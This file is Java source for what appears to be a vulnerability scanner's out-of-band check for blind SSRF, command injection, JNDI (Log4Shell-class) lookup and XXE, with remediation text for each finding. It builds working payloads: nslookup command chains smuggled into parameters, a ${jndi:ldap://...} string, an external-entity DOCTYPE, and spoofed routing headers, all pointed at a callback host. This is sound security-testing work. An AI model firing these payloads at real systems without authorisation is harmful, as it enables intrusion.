package com.omniburp.scan.checks;

import com.omniburp.fuzz.InsertionPoint;
import com.omniburp.model.Endpoint;
import com.omniburp.model.ParamLocation;
import com.omniburp.net.BodyFormat;
import com.omniburp.net.OobTracker;
import com.omniburp.net.RawRequest;
import com.omniburp.scan.Exchange;
import com.omniburp.scan.Finding;
import com.omniburp.scan.OptionSpec;
import com.omniburp.scan.Probes;
import com.omniburp.scan.ScanCheck;
import com.omniburp.scan.ScanContext;
import com.omniburp.util.Text;

import java.util.List;
import java.util.function.Function;

/** Vulnerabilities that show nothing in the response: the target is made to contact a unique Burp Collaborator host. */
public final class OobCheck implements ScanCheck {
    private final OobTracker oob;

    public OobCheck(OobTracker oob) {
        this.oob = oob;
    }

    @Override
    public String id() {
        return "oob";
    }

    @Override
    public String name() {
        return "Blind SSRF / RCE / XXE (out-of-band)";
    }

    @Override
    public String category() {
        return "Injection";
    }

    @Override
    public String description() {
        return "Makes the server contact a unique Burp Collaborator address through URLs, shell commands, JNDI lookups, XML entities and routing headers. "
                + "Callbacks that arrive hours later are still added to the scan.";
    }

    @Override
    public String unavailable() {
        return oob.unavailable();
    }

    @Override
    public List<OptionSpec> options() {
        return List.of(OptionSpec.number("maxParams", "Max parameters per endpoint", 12, null),
                OptionSpec.bool("headers", "Headers too", true, "Referer, X-Forwarded-Host, True-Client-IP and similar"),
                OptionSpec.number("wait", "Seconds to wait for callbacks", 15, null));
    }

    @Override
    public boolean appliesTo(Endpoint ep) {
        return !ep.kind.equals("static") && !ep.kind.equals("preflight");
    }

    private record Vector(String title, String severity, Function<String, String> payload, String detail, String fix) {}

    private static final Vector SSRF = new Vector("Server-side request forgery (out-of-band)", "high", h -> "http://" + h + "/", "The server requested a URL supplied in the parameter.",
            "Allow only known destinations, resolve and check the address before connecting, and block internal ranges.");
    private static final List<Vector> VALUES = List.of(SSRF,
            new Vector("Operating system command injection (out-of-band)", "critical", h -> ";nslookup " + host(h) + ";$(nslookup " + host(h) + ")&nslookup " + host(h) + "&`nslookup " + host(h) + "`",
                    "A shell command placed in the parameter was executed: the server looked up the unique host name.", "Do not pass input to a shell; call programs with an argument list."),
            new Vector("JNDI lookup of input (Log4Shell class)", "critical", h -> "${jndi:ldap://" + h + "/a}", "A logged value triggered a JNDI lookup.", "Update Log4j and disable message lookups."));

    private static String host(String h) {
        return h.replaceFirst(":\\d+$", "");
    }

    @Override
    public void run(ScanContext ctx) throws Exception {
        for (Endpoint ep : ctx.targets()) {
            if (ctx.cancelled()) return;
            RawRequest base = RawRequest.parse(ep.latest().request);
            for (InsertionPoint p : Probes.params(ep, false, ctx.optInt("maxParams", 12, 1, 100))) {
                for (Vector v : VALUES) {
                    if (ctx.cancelled()) return;
                    boolean keep = v != SSRF && p.location != ParamLocation.PATH;
                    probe(ctx, ep, v, Probes.label(p), x -> Probes.inject(base, p, (keep ? Text.nz(p.original) : "") + x));
                }
            }
            if (BodyFormat.of(base) == BodyFormat.Type.XML) {
                Vector xxe = new Vector("XML external entity injection (out-of-band)", "high", h -> "<!DOCTYPE r [<!ENTITY % x SYSTEM \"http://" + h + "/x.dtd\"> %x;]>",
                        "The XML parser loaded an external entity.", "Disable DOCTYPE declarations and external entities in the XML parser.");
                probe(ctx, ep, xxe, "body:DOCTYPE", x -> {
                    RawRequest r = base.copy();
                    int at = r.body.startsWith("<?xml") ? r.body.indexOf("?>") + 2 : 0;
                    r.body = r.body.substring(0, at) + x + r.body.substring(at);
                    return r;
                });
            }
            if (ctx.optBool("headers", true)) {
                for (String h : List.of("Referer", "X-Forwarded-Host", "True-Client-IP", "X-Wap-Profile", "X-Original-Host", "User-Agent")) {
                    if (ctx.cancelled()) return;
                    boolean ua = h.equals("User-Agent"), url = h.equals("Referer") || h.equals("X-Wap-Profile");
                    Vector v = ua ? VALUES.get(2) : new Vector("Server contacts a host taken from the " + h + " header", "medium", x -> url ? "http://" + x + "/" : x,
                            "The server or a system behind it used the header value as an address.", "Do not derive addresses from request headers.");
                    probe(ctx, ep, v, "header:" + h, x -> {
                        RawRequest r = base.copy();
                        r.setHeader(h, x);
                        return r;
                    });
                }
            }
            ctx.progress();
        }
        int wait = ctx.optInt("wait", 15, 0, 600);
        for (int i = 0; i < wait * 2 && !ctx.cancelled(); i++) {
            if (i % 4 == 0) oob.poll();
            Thread.sleep(500);
        }
        oob.poll();
    }

    private void probe(ScanContext ctx, Endpoint ep, Vector v, String at, Function<String, RawRequest> build) {
        Exchange[] sent = new Exchange[1];
        String[] payload = new String[1];
        String host = oob.host(i -> {
            // a DNS lookup alone can come from a proxy or a security product that inspects traffic
            boolean dnsOnly = v == SSRF && i.type().equalsIgnoreCase("DNS");
            ctx.finding(Finding.of(dnsOnly ? "low" : v.severity, v.title + (dnsOnly ? " — DNS only" : "")).endpoint(ep).at(at, payload[0]).confidence(dnsOnly ? "tentative" : "certain")
                    .evidence(i.type() + " contact from " + i.from() + " with " + i.host() + "\n" + i.detail()).detail(v.detail + " The host name was used in this one request only.").remediation(v.fix)
                    .exchange(sent[0]));
        });
        payload[0] = v.payload.apply(host);
        sent[0] = ctx.send(ep, build.apply(payload[0]));
    }
}
